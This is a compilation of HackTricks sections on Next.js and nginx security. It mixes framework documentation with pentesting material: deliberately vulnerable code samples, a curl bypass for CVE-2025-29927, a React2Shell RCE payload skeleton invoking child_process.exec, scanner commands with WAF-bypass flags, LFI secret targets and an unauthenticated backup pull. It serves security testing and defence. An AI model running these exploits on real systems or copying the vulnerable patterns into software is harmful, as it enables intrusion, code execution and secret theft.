> Source: HackTricks

---

## API Routes in the `pages` Directory (Next.js 12 and Earlier)

Before Next.js 13 introduced the `app` directory and enhanced routing capabilities, API routes were primarily defined within the `pages` directory. This approach is still widely used and supported in Next.js 12 and earlier versions.

> Source: HackTricks

---

## Basic API Route

**File Structure:**

```go
my-nextjs-app/ ├── pages/ │ └── api/ │ └── hello.js ├── package.json └── ...
```

**Implementation:**

```javascript
// pages/api/hello.js export default function handler(req, res) { res.status(200).json({ message: 'Hello, World!' }); }
```

**Explanation:** - **Location:** API routes reside under the `pages/api/` directory. - **Export:** Use `export default` to define the handler function. - **Function Signature:** The handler receives `req` (HTTP request) and `res` (HTTP response) objects. - **Routing:** The file name (`hello.js`) maps to the endpoint `/api/hello`.

> Source: HackTricks

---

## Dynamic API Routes

**File Structure:**

```bash
my-nextjs-app/ ├── pages/ │ └── api/ │ └── users/ │ └── [id].js ├── package.json └── ...
```

**Implementation:**

```javascript
// pages/api/users/[id].js export default function handler(req, res) { const { query: { id }, method, } = req; switch (method) { case 'GET': // Fetch user data based on 'id' res.status(200).json({ userId: id, name: 'John Doe' }); break; case 'PUT': // Update user data based on 'id' res.status(200).json({ message: `User ${id} updated.` }); break; case 'DELETE': // Delete user based on 'id' res.status(200).json({ message: `User ${id} deleted.` }); break; default: res.setHeader('Allow', ['GET', 'PUT', 'DELETE']); res.status(405).end(`Method ${method} Not Allowed`); } }
```

**Explanation:** - **Dynamic Segments:** Square brackets (`[id].js`) denote dynamic route segments. - **Accessing Parameters:** Use `req.query.id` to access the dynamic parameter. - **Handling Methods:** Utilize conditional logic to handle different HTTP methods (`GET`, `PUT`, `DELETE`, etc.).

> Source: HackTricks

---

## Handling Different HTTP Methods

While the basic API route example handles all HTTP methods within a single function, you can structure your code to handle each method explicitly for better clarity and maintainability. **Example:**

```javascript
// pages/api/posts.js export default async function handler(req, res) { const { method } = req; switch (method) { case 'GET': // Handle GET request res.status(200).json({ message: 'Fetching posts.' }); break; case 'POST': // Handle POST request res.status(201).json({ message: 'Post created.' }); break; default: res.setHeader('Allow', ['GET', 'POST']); res.status(405).end(`Method ${method} Not Allowed`); } }
```

**Best Practices:** - **Separation of Concerns:** Clearly separate logic for different HTTP methods. - **Response Consistency:** Ensure consistent response structures for ease of client-side handling. - **Error Handling:** Gracefully handle unsupported methods and unexpected errors.

> Source: HackTricks

---

## CORS Configuration

Control which origins can access your API routes, mitigating Cross-Origin Resource Sharing (CORS) vulnerabilities. **Bad Configuration Example:** ```javascript // app/api/data/route.js export async function GET(request) { return new Response(JSON.stringify({ data: "Public Data" }), { status: 200, headers: { "Access-Control-Allow-Origin": "*", // Allows any origin "Access-Control-Allow-Methods": "GET, POST, PUT, DELETE", }, }) } ``` CORS headers can also be applied centrally to matching API routes in **`middleware.ts`**: ```javascript // app/middleware.ts import { NextResponse } from "next/server" import type { NextRequest } from "next/server" export function middleware(request: NextRequest) { const allowedOrigins = [ "https://yourdomain.com", "https://sub.yourdomain.com", ] const origin = request.headers.get("Origin") const response = NextResponse.next() if (allowedOrigins.includes(origin || "")) { response.headers.set("Access-Control-Allow-Origin", origin || "") response.headers.set( "Access-Control-Allow-Methods", "GET, POST, PUT, DELETE, OPTIONS" ) response.headers.set( "Access-Control-Allow-Headers", "Content-Type, Authorization" ) // If credentials are needed: // …
```

> Source: HackTricks

---

## Server code exposure in Client Side

Modules can accidentally be shared between server and client components. Mark a module as server-only so that importing it into a client component produces a build-time error:

```js
import "server-only"
```

> Source: HackTricks

---

## Authentication and Authorization

**Approach:** - **Session-Based Authentication:** Use cookies to manage user sessions. - **Token-Based Authentication:** Implement JWTs for stateless authentication. - **Third-Party Providers:** Integrate with OAuth providers (e.g., Google, GitHub) using libraries like `next-auth`. **Security Practices:** - **Secure Cookies:** Set `HttpOnly`, `Secure`, and `SameSite` attributes. - **Password Hashing:** Always hash passwords before storing them. - **Input Validation:** Prevent injection attacks by validating and sanitizing inputs. **Example:**

```javascript
// pages/api/login.js import { sign } from "jsonwebtoken" import { serialize } from "cookie" export default async function handler(req, res) { const { username, password } = req.body // Validate user credentials if (username === "admin" && password === "password") { const token = sign({ username }, process.env.JWT_SECRET, { expiresIn: "1h", }) res.setHeader( "Set-Cookie", serialize("auth", token, { path: "/", httpOnly: true, secure: true, sameSite: "strict", }) ) res.status(200).json({ message: "Logged in" }) } else { res.status(401).json({ error: "Invalid credentials" }) } }
```

> Source: HackTricks

---

## Environment Variables and Configuration

**Purpose:** Manage sensitive information and configuration settings outside the codebase. **Best Practices:** - **Use `.env` Files:** Store variables like API keys in `.env.local` (excluded from version control). - **Access Variables Securely:** Use `process.env.VARIABLE_NAME` to access environment variables. - **Never Expose Secrets on the Client:** Ensure that sensitive variables are only used server-side. **Example:**

```javascript
// Server-only module: lib/data.js import "server-only" export function getApiKey() { return process.env.API_KEY }
```

**Note:** Keep secrets out of the `env` object in `next.config.js`, do not give them a `NEXT_PUBLIC_` prefix, and access them only from server code. The `server-only` marker helps prevent accidental client imports.

> Source: HackTricks

---

## Performance Optimization

**Strategies:** - **Image Optimization:** Use Next.js's `next/image` component for automatic image optimization. - **Code Splitting:** Leverage dynamic imports to split code and reduce initial load times. - **Caching:** Implement caching strategies for API responses and static assets. - **Lazy Loading:** Load components or assets only when they are needed. **Example:**

```jsx
// Dynamic Import with Code Splitting import dynamic from "next/dynamic" const HeavyComponent = dynamic(() => import("../components/HeavyComponent"), { loading: () => Loading..., })
```

> Source: HackTricks

---

## Useful server artifacts to target via LFI/download endpoints

If you find a path traversal or download API in a Next.js app, target compiled artifacts that leak server-side secrets and auth logic: - `.env` / `.env.local` for session secrets and provider credentials. - `.next/routes-manifest.json` and `.next/build-manifest.json` for a complete route list. - `.next/server/pages/api/auth/[...nextauth].js` to recover the compiled NextAuth configuration (often contains fallback passwords when `process.env` values are unset). - `next.config.js` / `next.config.mjs` to review rewrites, redirects and middleware routing.

> Source: HackTricks

---

## File-Based Routing in the `app` Directory

The `app` directory is the cornerstone of routing in the latest Next.js versions. It leverages the filesystem to define routes, making route management intuitive and scalable. Handling the Root Path / **File Structure:** ```arduino my-nextjs-app/ ├── app/ │ ├── layout.tsx │ └── page.tsx ├── public/ ├── next.config.js └── ... ``` **Key Files:** - **`app/page.tsx`**: Handles requests to the root path `/`. - **`app/layout.tsx`**: Defines the layout for the application, wrapping around all pages. **Implementation:** ```tsx // app/page.tsx export default function HomePage() { return ( <h1>Welcome to the Home Page!</h1> This is the root route. ); } ``` **Explanation:** - **Route Definition:** The `page.tsx` file directly under the `app` directory corresponds to the `/` route. - **Rendering:** This component renders the content for the home page. - **Layout Integration:** The `HomePage` component is wrapped by the `layout.tsx`, which can include headers, footers, and other common elements. Handling Other Static Paths **Example: `/about` Route** **File Structure:** ```arduino my-nextjs-app/ ├── app/ │ ├── about/ │ │ └── page.tsx │ ├── layout.tsx │ └── page.tsx ├── public/ ├── …
```

> Source: HackTricks

---

## Potential Client-Side Vulnerabilities

While Next.js provides a secure foundation, improper coding practices can introduce vulnerabilities. Key client-side vulnerabilities include: Cross-Site Scripting (XSS) XSS attacks occur when malicious scripts are injected into trusted websites. Attackers can execute scripts in users' browsers, stealing data or performing actions on behalf of the user. **Example of Vulnerable Code:** ```jsx // Dangerous: Injecting user input directly into HTML function Comment({ userInput }) { return } ``` **Why It's Vulnerable:** Using `dangerouslySetInnerHTML` with untrusted input allows attackers to inject malicious scripts. Client-Side Template Injection Occurs when user inputs are improperly handled in templates, allowing attackers to inject and execute templates or expressions. **Example of Vulnerable Code:** ```jsx import React from "react" import ejs from "ejs" function RenderTemplate({ template, data }) { const html = ejs.render(template, data) return } ``` **Why It's Vulnerable:** If `template` or `data` includes malicious content, it can lead to execution of unintended code. Client Path Traversal}} /> } ``` **Why It's Vulnerable:** If `template` or `data` includes malicious content, it …
```

> Source: HackTricks

---

## Why It's Vulnerable

- **Lack of Input Validation**: The client-side allows arbitrary `filePath` inputs, enabling path traversal. - **Trusting Client Inputs**: The server-side API trusts and processes the `filePath` without sanitization. - **Potential API Actions**: If the API endpoint performs state-changing actions (e.g., delete, modify files), it can be exploited via CSPT.

> Source: HackTricks

---

## Recon: static export route discovery via _buildManifest

When `nextExport`/`autoExport` are true (static export), Next.js exposes the `buildId` in the HTML and serves a build manifest at `/_next/static/<buildId>/_buildManifest.js`. The `sortedPages` array and route→chunk mapping there enumerate every prerendered page without brute force. - Grab the buildId from the root response (often printed at the bottom) or from `<script>` tags loading `/_next/static/<buildId>/...`. - Fetch the manifest and extract routes:

```bash
build=$(curl -s http://target/ | grep -oE '"buildId":"[^"]+"' | cut -d: -f2 | tr -d '"') curl -s "http://target/_next/static/${build}/_buildManifest.js" | grep -oE '"(/[a-zA-Z0-9_\[\]\-/]+)"' | tr -d '"'
```

- Use the discovered paths (for example `/docs`, `/docs/content/examples`, `/signin`) to drive auth testing and endpoint discovery.

> Source: HackTricks

---

## Core Directories and Files

- **public/:** Hosts static assets such as images, fonts, and other files. Files here are accessible at the root path (`/`). - **app/:** Central directory for your application’s pages, layouts, components, and API routes. Embraces the **App Router** paradigm, enabling advanced routing features and server-client component segregation. - **app/layout.tsx:** Defines the root layout for your application, wrapping around all pages and providing consistent UI elements like headers, footers, and navigation bars. - **app/page.tsx:** Serves as the entry point for the root route `/`, rendering the home page. - **app/[route]/page.tsx:** Handles static and dynamic routes. Each folder within `app/` represents a route segment, and `page.tsx` within those folders corresponds to the route's component. - **app/api/:** Common location for App Router Route Handlers. These are the App Router equivalent of Pages Router API Routes; their deployment runtime depends on the hosting configuration. - **app/components/:** Houses reusable React components that can be utilized across different pages and layouts. - **app/styles/:** Contains global CSS files and CSS Modules for component-scoped styling. - …

> Source: HackTricks

---

## Typical File Structure

A Next.js project commonly follows a file and directory structure that supports routing, request handlers, and static assets. The exact layout depends on whether it uses the App Router, Pages Router, or both. The following example uses the App Router:

```lua
my-nextjs-app/ ├── node_modules/ ├── public/ │ ├── images/ │ │ └── logo.png │ └── favicon.ico ├── app/ │ ├── api/ │ │ └── hello/ │ │ └── route.ts │ ├── layout.tsx │ ├── page.tsx │ ├── about/ │ │ └── page.tsx │ ├── dashboard/ │ │ ├── layout.tsx │ │ └── page.tsx │ ├── components/ │ │ ├── Header.tsx │ │ └── Footer.tsx │ ├── styles/ │ │ ├── globals.css │ │ └── Home.module.css │ └── utils/ │ └── api.ts ├── .env.local ├── next.config.js ├── tsconfig.json ├── package.json ├── README.md └── yarn.lock / package-lock.json
```

> Source: HackTricks

---

## Custom Server (Optional)

**Purpose:** While Next.js comes with a built-in server, you can create a custom server for advanced use cases like custom routing or integrating with existing backend services. **Note:** Using a custom server can limit deployment options, especially on platforms like Vercel that optimize for Next.js's built-in server. **Example:**

```javascript
// server.js const express = require("express") const next = require("next") const dev = process.env.NODE_ENV !== "production" const app = next({ dev }) const handle = app.getRequestHandler() app.prepare().then(() => { const server = express() // Custom route server.get("/a", (req, res) => { return app.render(req, res, "/a") }) // Default handler server.all("*", (req, res) => { return handle(req, res) }) server.listen(3000, (err) => { if (err) throw err console.log("> Ready on http://localhost:3000") }) })
```

> Source: HackTricks

---

## Middleware authorization bypass (CVE-2025-29927)

If authorization is enforced in middleware, affected Next.js releases (<12.3.5 / 13.5.9 / 14.2.25 / 15.2.3) can be bypassed by injecting the `x-middleware-subrequest` header. The framework will skip middleware recursion and return the protected page. - Baseline behavior is typically a 307 redirect to a login route like `/api/auth/signin`. - Send a long `x-middleware-subrequest` value (repeat `middleware` to hit `MAX_RECURSION_DEPTH`) to flip the response to 200:

```bash
curl -i "http://target/docs" \ -H "x-middleware-subrequest: middleware:middleware:middleware:middleware:middleware"
```

- Because authenticated pages pull many subresources, add the header to every request (e.g., Burp Match/Replace with an empty match string) to keep assets from redirecting.

> Source: HackTricks

---

## `next.config.js`

**Location:** Root of the project. **Purpose:** Configures Next.js behavior, enabling or disabling features, customizing webpack configurations, setting environment variables, and configuring several security features. **Key Security Configurations:** Security Headers Security headers enhance the security of your application by instructing browsers on how to handle content. They help mitigate various attacks like Cross-Site Scripting (XSS), Clickjacking, and MIME type sniffing: - Content Security Policy (CSP) - X-Frame-Options - X-Content-Type-Options - Strict-Transport-Security (HSTS) - Referrer Policy **Examples:**

```javascript
// next.config.js module.exports = { async headers() { return [ { source: "/(.*)", // Apply to all routes headers: [ { key: "X-Frame-Options", value: "DENY", }, { key: "Content-Security-Policy", value: "default-src *; script-src 'self' 'unsafe-inline' 'unsafe-eval';", }, { key: "X-Content-Type-Options", value: "nosniff", }, { key: "Strict-Transport-Security", value: "max-age=63072000; includeSubDomains; preload", // Enforces HTTPS }, { key: "Referrer-Policy", value: "no-referrer", // Completely hides referrer }, // Additional headers... ], }, ] }, }
```

…

> Source: HackTricks

---

## a. Exposing Sensitive Modules

**Bad Configuration Example:**

```javascript
// next.config.js module.exports = { webpack: (config, { isServer }) => { if (!isServer) { config.resolve.alias["@sensitive"] = path.join(__dirname, "secret-folder") } return config }, }
```

**Problem:** - **Exposing Sensitive Paths:** Aliasing sensitive directories and allowing client-side access can leak confidential information. - **Bundling Secrets:** If sensitive files are bundled for the client, their contents become accessible through source maps or inspecting the client-side code. **How attackers abuse it:** Attackers can access or reconstruct the application's directory structure, potentially finding and exploiting sensitive files or data.

> Source: HackTricks

---

## a. Exposing Sensitive Variables

**Bad Configuration Example:**

```javascript
// next.config.js module.exports = { env: { SECRET_API_KEY: process.env.SECRET_API_KEY, // Exposed: next.config.js env values enter the JS bundle NEXT_PUBLIC_API_URL: process.env.NEXT_PUBLIC_API_URL, }, }
```

**Problem:** - **`SECRET_API_KEY`:** Values declared under the `env` key in `next.config.js` are always included in the JavaScript bundle, regardless of their name. For variables loaded normally from the process or `.env` files, `NEXT_PUBLIC_` is what opts a value into browser bundling. **How attackers abuse it:** If sensitive variables are exposed to the client, attackers can retrieve them by inspecting the client-side code or network requests, gaining unauthorized access to APIs, databases, or other services. Redirects Manage URL redirections and rewrites within your application, ensuring that users are directed appropriately without introducing open redirect vulnerabilities.

> Source: HackTricks

---

## a. Open Redirect Vulnerability

**Bad Configuration Example:**

```javascript
// app/redirect/route.js import { NextResponse } from "next/server" export function GET(request) { const destination = request.nextUrl.searchParams.get("url") return NextResponse.redirect(destination) // Vulnerable: no destination allowlist }
```

**Problem:** - **Dynamic Destination:** Allows users to specify any URL, enabling open redirect attacks. - **Trusting User Input:** Redirects to URLs provided by users without validation can lead to phishing, malware distribution, or credential theft. **How attackers abuse it:** Attackers can craft URLs that appear to originate from your domain but redirect users to malicious sites. For example:

```bash
https://yourdomain.com/redirect?url=https://malicious-site.com
```

Users trusting the original domain might unknowingly navigate to harmful websites. Webpack Configuration Customize Webpack configurations for your Next.js application, which can inadvertently introduce security vulnerabilities if not handled cautiously.

> Source: HackTricks

---

## **`pages/_app.js`**

**Purpose:** Overrides the default App component, allowing for global state, styles, and layout components. **Use Cases:** - Injecting global CSS. - Adding layout wrappers. - Integrating state management libraries. **Example:**

```jsx
// pages/_app.js import "../styles/globals.css" function MyApp({ Component, pageProps }) { return <Component {...pageProps} /> } export default MyApp
```

> Source: HackTricks

---

## **`pages/_document.js`**

**Purpose:** Overrides the default Document, enabling customization of the HTML and Body tags. **Use Cases:** - Modifying the `<html>` or `<body>` tags. - Adding meta tags or custom scripts. - Integrating third-party fonts. **Example:**

```jsx
// pages/_document.js import Document, { Html, Head, Main, NextScript } from "next/document" class MyDocument extends Document { render() { return ( <Html lang="en"> <Head>{/* Custom fonts or meta tags */}</Head> <body> <Main /> <NextScript /> </body> </Html> ) } } export default MyDocument
```

> Source: HackTricks

---

## Next.js Server Actions Enumeration (hash to function name via source maps)

Modern Next.js uses “Server Actions” that execute on the server but are invoked from the client. In production these invocations are opaque: all POSTs land on a common endpoint and are distinguished by a build-specific hash sent in the `Next-Action` header. Example:

```http
POST / Next-Action: a9f8e2b4c7d1...
```

When `productionBrowserSourceMaps` is enabled, minified JS chunks contain calls to `createServerReference(...)` that leak enough structure (plus associated source maps) to recover a mapping between the action hash and the original function name. This lets you translate hashes observed in `Next-Action` into concrete targets like `deleteUserAccount()` or `exportFinancialData()`.

> Source: HackTricks

---

## Burp automation

- NextjsServerActionAnalyzer (Burp extension) automates the above in Burp: - Mines proxy history for JS chunks, extracts `createServerReference(...)` entries, and parses source maps when available. - Maintains a searchable hash↔function-name dictionary and de-duplicates across builds by function name. - Can locate a valid template POST and open a ready-to-send Repeater tab with the target action’s hash swapped in. - Repo: https://github.com/Adversis/NextjsServerActionAnalyzer

> Source: HackTricks

---

## Exercising hidden actions (template-based request)

Take a valid POST observed in-proxy as a template and swap the `Next-Action` value to target another discovered action:

```http
# Before Next-Action: a9f8e2b4c7d1 # After Next-Action: b7e3f9a2d8c5
```

Replay in Repeater and test authorization, input validation and business logic of otherwise unreachable actions.

> Source: HackTricks

---

## Extraction approach (regex on minified JS + optional source maps)

Search downloaded JS chunks for `createServerReference` and extract the hash and the function/source symbol. Two useful patterns:

```regex
# Strict pattern for standard minification createServerReference\)"([a-f0-9]{40,})",\w+\.callServer,void 0,\w+\.findSourceMapURL,"([^"]+)"\) # Flexible pattern handling various minification styles createServerReference[^\"]*"([a-f0-9]{40,})"[^\"]*"([^"]+)"\s*\)
```

- Group 1: server action hash (40+ hex chars) - Group 2: symbol or path that can be resolved to the original function via the source map when present If the script advertises a source map (trailer comment `//# sourceMappingURL=<...>.map`), fetch it and resolve the symbol/path to the original function name.

> Source: HackTricks

---

## Notes and limitations

- Requires `productionBrowserSourceMaps` enabled in production to recover names from bundles/source maps. - Function-name disclosure is not a vulnerability by itself; use it to guide discovery and test each action’s authorization.

> Source: HackTricks

---

## Practical workflow

- Passive discovery while browsing: capture requests with `Next-Action` headers and JS chunk URLs. - Fetch the referenced JS bundles and accompanying `*.map` files (when present). - Run the regex above to build a hash↔name dictionary. - Use the dictionary to target testing: - Name-driven triage (e.g., `transferFunds`, `exportFinancialData`). - Track coverage across builds by function name (hashes rotate across builds).

> Source: HackTricks

---

## React Server Components Flight protocol deserialization RCE (CVE-2025-55182)

Next.js App Router deployments that expose Server Actions on `react-server-dom-webpack` **19.0.0–19.2.0 (Next.js 15.x/16.x)** contain a critical server-side prototype pollution during **Flight** chunk deserialization. By crafting `$` references inside a Flight payload an attacker can pivot from polluted prototypes to arbitrary JavaScript execution and then to OS command execution inside the Node.js process.

> Source: HackTricks

---

## Mapping React Server Function exposure

React Server Functions (RSF) are any functions that include the `'use server';` directive. Every form action, mutation, or fetch helper bound to one of those functions becomes an RSC Flight endpoint that will happily deserialize attacker-supplied payloads. Useful recon steps derived from React2Shell assessments: - **Static inventory:** look for the directive to understand how many RSFs are being automatically exposed by the framework.

```bash
rg -n "'use server';" -g"*.{js,ts,jsx,tsx}" app/
```

- **App Router defaults:** `create-next-app` enables the App Router + `app/` directory by default, which silently turns every route into an RSC-capable endpoint. App Router assets such as `/_next/static/chunks/app/` or responses that stream Flight chunks over `text/x-component` are strong Internet-facing fingerprints. - **Implicitly vulnerable RSC deployments:** React’s own advisory notes that apps shipping the RSC runtime can be exploitable **even without explicit RSFs**, so treat any build using `react-server-dom-*` 19.0.0–19.2.0 as suspect. - **Other frameworks bundling RSC:** Vite RSC, Parcel RSC, React Router RSC preview, RedwoodSDK, Waku, etc. reuse the same serializer and inherit the …

> Source: HackTricks

---

## Payload skeleton

```json
{ "then": "$1:__proto__:then", "status": "resolved_model", "reason": -1, "value": "{\"then\":\"$B1337\"}", "_response": { "_prefix": "require('child_process').exec('id')", "_chunks": "$Q2", "_formData": { "get": "$1:constructor:constructor" } } }
```

> Source: HackTricks

---

## Remote detection oracle

Assetnote’s [`react2shell-scanner`](https://github.com/assetnote/react2shell-scanner) sends a crafted multipart Flight request to candidate paths and watches server-side behavior: - **Default mode** executes a deterministic RCE payload (math operation reflected via `X-Action-Redirect`) proving code execution. - **`--safe-check` mode** purposefully malforms the Flight message so patched servers return `200/400`, while vulnerable targets emit `HTTP/500` responses containing the `E{"digest"` substring inside the body. That `(500 + digest)` pair is currently the most reliable remote oracle published by defenders. - Built-in `--waf-bypass`, `--vercel-waf-bypass`, and `--windows` switches adjust payload layout, prepend junk, or swap OS commands so you can probe real Internet assets.

```bash
python3 scanner.py -u https://target.tld --path /app/api/submit --safe-check python3 scanner.py -l hosts.txt -t 20 --waf-bypass -o vulnerable.json
```

> Source: HackTricks

---

## Version coverage (React2Shell)

- `react-server-dom-webpack`, `react-server-dom-parcel`, `react-server-dom-turbopack`: **vulnerable** in 19.0.0, 19.1.0–19.1.1 and 19.2.0; **patched** in 19.0.1, 19.1.2 and 19.2.1 respectively. - **Next.js stable:** App Router releases 15.0.0–16.0.6 embed the vulnerable RSC stack. Patch trains 15.0.5 / 15.1.9 / 15.2.6 / 15.3.6 / 15.4.8 / 15.5.7 / 16.0.7 include fixed deps, so any build below those versions is high-value. - **Next.js canary:** `14.3.0-canary.77+` also ships the buggy runtime and currently lacks patched canary drops, making those fingerprints strong exploitation candidates.

> Source: HackTricks

---

## Server-Side Rendering (SSR)

With request-time server-side rendering, a page is rendered on the server for each request and returned as HTML. The built-in Next.js server supports this model; a custom server is only needed for requirements the built-in server cannot meet. **Use Cases:** - Dynamic content that changes frequently. - SEO optimization, as search engines can crawl the fully rendered page. **Implementation:**

```jsx
// pages/index.js export async function getServerSideProps(context) { const res = await fetch("https://api.example.com/data") const data = await res.json() return { props: { data } } } function HomePage({ data }) { return {data.title} } export default HomePage
```

> Source: HackTricks

---

## Serverless Functions (API Routes)

Next.js supports API endpoints through App Router Route Handlers and Pages Router API Routes. Platforms may deploy them as serverless functions, but they can also run in a persistent Node.js server. **Use Cases:** - Handling form submissions. - Interacting with databases. - Processing data or integrating with third-party APIs. **Implementation:** With the introduction of the `app` directory in Next.js 13, routing and API handling have become more flexible and powerful. This modern approach aligns closely with the file-based routing system but introduces enhanced capabilities, including support for server and client components.

> Source: HackTricks

---

## Basic Route Handler

**File Structure:**

```go
my-nextjs-app/ ├── app/ │ └── api/ │ └── hello/ │ └── route.js ├── package.json └── ...
```

**Implementation:**

```javascript
// app/api/hello/route.js export async function POST(request) { return new Response(JSON.stringify({ message: "Hello from App Router!" }), { status: 200, headers: { "Content-Type": "application/json" }, }) } // Client-side fetch to access the API endpoint fetch("/api/submit", { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ name: "John Doe" }), }) .then((res) => res.json()) .then((data) => console.log(data))
```

**Explanation:** - **Location:** API routes are placed under the `app/api/` directory. - **File Naming:** Each API endpoint resides in its own folder containing a `route.js` or `route.ts` file. - **Exported Functions:** Instead of a single default export, specific HTTP method functions (e.g., `GET`, `POST`) are exported. - **Response Handling:** Use the `Response` constructor to return responses, allowing more control over headers and status codes.

> Source: HackTricks

---

## How to handle other paths and methods:

Handling Specific HTTP Methods Next.js 13+ allows you to define handlers for specific HTTP methods within the same `route.js` or `route.ts` file, promoting clearer and more organized code. **Example:**

```javascript
// app/api/users/[id]/route.js export async function GET(request, { params }) { const { id } = params // Fetch user data based on 'id' return new Response(JSON.stringify({ userId: id, name: "Jane Doe" }), { status: 200, headers: { "Content-Type": "application/json" }, }) } export async function PUT(request, { params }) { const { id } = params // Update user data based on 'id' return new Response(JSON.stringify({ message: `User ${id} updated.` }), { status: 200, headers: { "Content-Type": "application/json" }, }) } export async function DELETE(request, { params }) { const { id } = params // Delete user based on 'id' return new Response(JSON.stringify({ message: `User ${id} deleted.` }), { status: 200, headers: { "Content-Type": "application/json" }, }) }
```

**Explanation:** - **Multiple Exports:** Each HTTP method (`GET`, `PUT`, `DELETE`) has its own exported function. - **Parameters:** The second argument provides access to route parameters via `params`. - **Enhanced …

> Source: HackTricks

---

## Static Site Generation (SSG)

Pages are pre-rendered at build time, resulting in faster load times and reduced server load. **Use Cases:** - Content that doesn't change frequently. - Blogs, documentation, marketing pages. **Implementation:**

```jsx
// pages/index.js export async function getStaticProps() { const res = await fetch("https://api.example.com/data") const data = await res.json() return { props: { data }, revalidate: 60 } // Revalidate every 60 seconds } function HomePage({ data }) { return {data.title} } export default HomePage
```

> Source: HackTricks

---

## Alias LFI misconfiguration <a href="#alias-lfi-misconfiguration" id="alias-lfi-misconfiguration"></a>

In the configuration files of Nginx, a close inspection is warranted for the "location" directives. A vulnerability known as Local File Inclusion (LFI) can be inadvertently introduced through a configuration that resembles the following:

```
location /imgs { alias /path/images/; }
```

This configuration is prone to LFI attacks due to the server interpreting requests like `/imgs../flag.txt` as an attempt to access files outside the intended directory, effectively resolving to `/path/images/../flag.txt`. This flaw allows attackers to retrieve files from the server's filesystem that should not be accessible via the web. To mitigate this vulnerability, the configuration should be adjusted to:

```
location /imgs/ { alias /path/images/; }
```

More info: [https://www.acunetix.com/vulnerabilities/web/path-traversal-via-misconfigured-nginx-alias/](https://www.acunetix.com/vulnerabilities/web/path-traversal-via-misconfigured-nginx-alias/) Acunetix tests:

```
alias../ => HTTP status code 403 alias.../ => HTTP status code 404 alias../../ => HTTP status code 403 alias../../../../../../../../../../../ => HTTP status code 400 alias../ => HTTP status code 403
```

> Source: HackTricks

---

## HTTP/2 Rapid Reset resilience (CVE-2023-44487 behavior)

The HTTP/2 Rapid Reset attack (CVE-2023-44487) still affects nginx when operators crank `keepalive_requests` or `http2_max_concurrent_streams` beyond the defaults: an attacker opens one HTTP/2 connection, floods it with thousands of streams, then immediately issues `RST_STREAM` frames so the concurrency ceiling is never reached while CPU keeps burning on tear-down logic. Nginx defaults (128 concurrent streams, 1000 keepalive requests) keep the blast radius small; pushing those limits "substantially higher" makes it trivial to starve workers even from a single client (see the F5 write-up referenced below). **Detection tips**

```bash
# Highlight risky knobs rg -n "http2_max_concurrent_streams" /etc/nginx/ rg -n "keepalive_requests" /etc/nginx/
```

Hosts that reveal unusually high values for those directives are prime targets: one HTTP/2 client can loop through stream creation and instant `RST_STREAM` frames to keep CPU pegged without tripping the concurrency cap.

> Source: HackTricks

---

## HTTP/2 upstream request injection with `proxy_set_body`

A newer nginx-specific audit point is the combination of **`proxy_http_version 2;`** and **`proxy_set_body`**. In the vulnerable 2026 advisory window, nginx could build an upstream HTTP/2 DATA frame whose announced length wrapped while the **full attacker-influenced body bytes** were still forwarded to the upstream peer. The practical consequence is that the upstream may interpret the trailing bytes as **new HTTP/2 frame headers / payload**, turning a body rewrite primitive into an **upstream request injection / desynchronization** primitive. This is especially interesting in internal API-gateway style deployments where nginx speaks HTTP/2 to the backend and the request body is rebuilt from user-controlled variables. Example audit pattern:

```nginx
location /api/relay { proxy_pass http://backend; proxy_http_version 2; proxy_set_body $arg_data; }
```

> Source: HackTricks

---

## Testing idea

If you can influence the bytes copied into `proxy_set_body`, send unusually large values and watch for: - upstream-only `RST_STREAM` / `GOAWAY` errors - backend behavior that differs from nginx access logs - responses that suggest the upstream parsed **more than one logical frame** from a single proxied request This is conceptually related to [HTTP/2 request smuggling and downgrading issues](../../pentesting-web/http-request-smuggling/request-smuggling-in-http-2-downgrades.md), but here the trust boundary is between **nginx and its HTTP/2 upstream peer**.

> Source: HackTricks

---

## What to look for

- `proxy_http_version 2;` in any reverse-proxy location - `proxy_set_body` fed from **request parameters, headers, captures, or variables** - Internal gRPC / HTTP/2 backends where an injected frame can change request semantics or reset other streams

> Source: HackTricks

---

## HTTP/3 QUIC module remote DoS & leak (2024)

During 2024 Nginx disclosed CVE-2024-31079, CVE-2024-32760, CVE-2024-34161 and CVE-2024-35200 showing that a **single hostile QUIC session** can crash worker processes or leak memory whenever the experimental `ngx_http_v3_module` is compiled in and a `listen ... quic` socket is exposed. Impacted builds are 1.25.0–1.25.5 and 1.26.0, while 1.27.0/1.26.1 ship the fixes; the memory disclosure (CVE-2024-34161) additionally requires MTUs larger than 4096 bytes to surface sensitive data (details in the 2024 nginx advisory referenced below). **Recon & exploitation hints** - HTTP/3 is opt-in, so scan for `Alt-Svc: h3=":443"` responses or brute-force UDP/443 QUIC handshakes; once confirmed, fuzz the handshake and STREAM frames with custom `quiche-client`/`nghttp3` payloads to trigger worker crashes and force log leakage. - Quickly fingerprint target support with:

```bash
nginx -V 2>&1 | grep -i http_v3 rg -n "listen .*quic" /etc/nginx/
```

> Source: HackTricks

---

## Missing root location <a href="#missing-root-location" id="missing-root-location"></a>

When configuring the Nginx server, the **root directive** plays a critical role by defining the base directory from which files are served. Consider the example below:

```bash
server { root /etc/nginx; location /hello.txt { try_files $uri $uri/ =404; proxy_pass http://127.0.0.1:8080/; } }
```

In this configuration, `/etc/nginx` is designated as the root directory. This setup allows access to files within the specified root directory, such as `/hello.txt`. However, it's crucial to note that only a specific location (`/hello.txt`) is defined. There's no configuration for the root location (`location / {...}`). This omission means that the root directive applies globally, enabling requests to the root path `/` to access files under `/etc/nginx`. A critical security consideration arises from this configuration. A simple `GET` request, like `GET /nginx.conf`, could expose sensitive information by serving the Nginx configuration file located at `/etc/nginx/nginx.conf`. Setting the root to a less sensitive directory, like `/etc`, could mitigate this risk, yet it still may allow unintended access to other critical files, including other configuration files, access logs, and even encrypted …

> Source: HackTricks

---

## Nginx UI pre-auth backup export + crypto material leakage

**Nginx UI** is a separate admin panel for nginx, not the nginx daemon itself. In **Nginx UI < 2.3.3**, the backup export endpoint may be reachable **without authentication** and the response can also leak the **AES-256-CBC key and IV** needed to decrypt the backup via the `X-Backup-Security` header. This turns an "encrypted backup download" into immediate **credential / token / private-key disclosure**.

> Source: HackTricks

---

## Check exposed API endpoints and pull the backup

Even when most `/api/*` routes return `403`, test backup-style endpoints directly:

```bash
curl -s http://admin.example/api/install curl -s -D headers.txt -o backup.zip http://admin.example/api/backup grep -i '^X-Backup-Security:' headers.txt unzip -l backup.zip
```

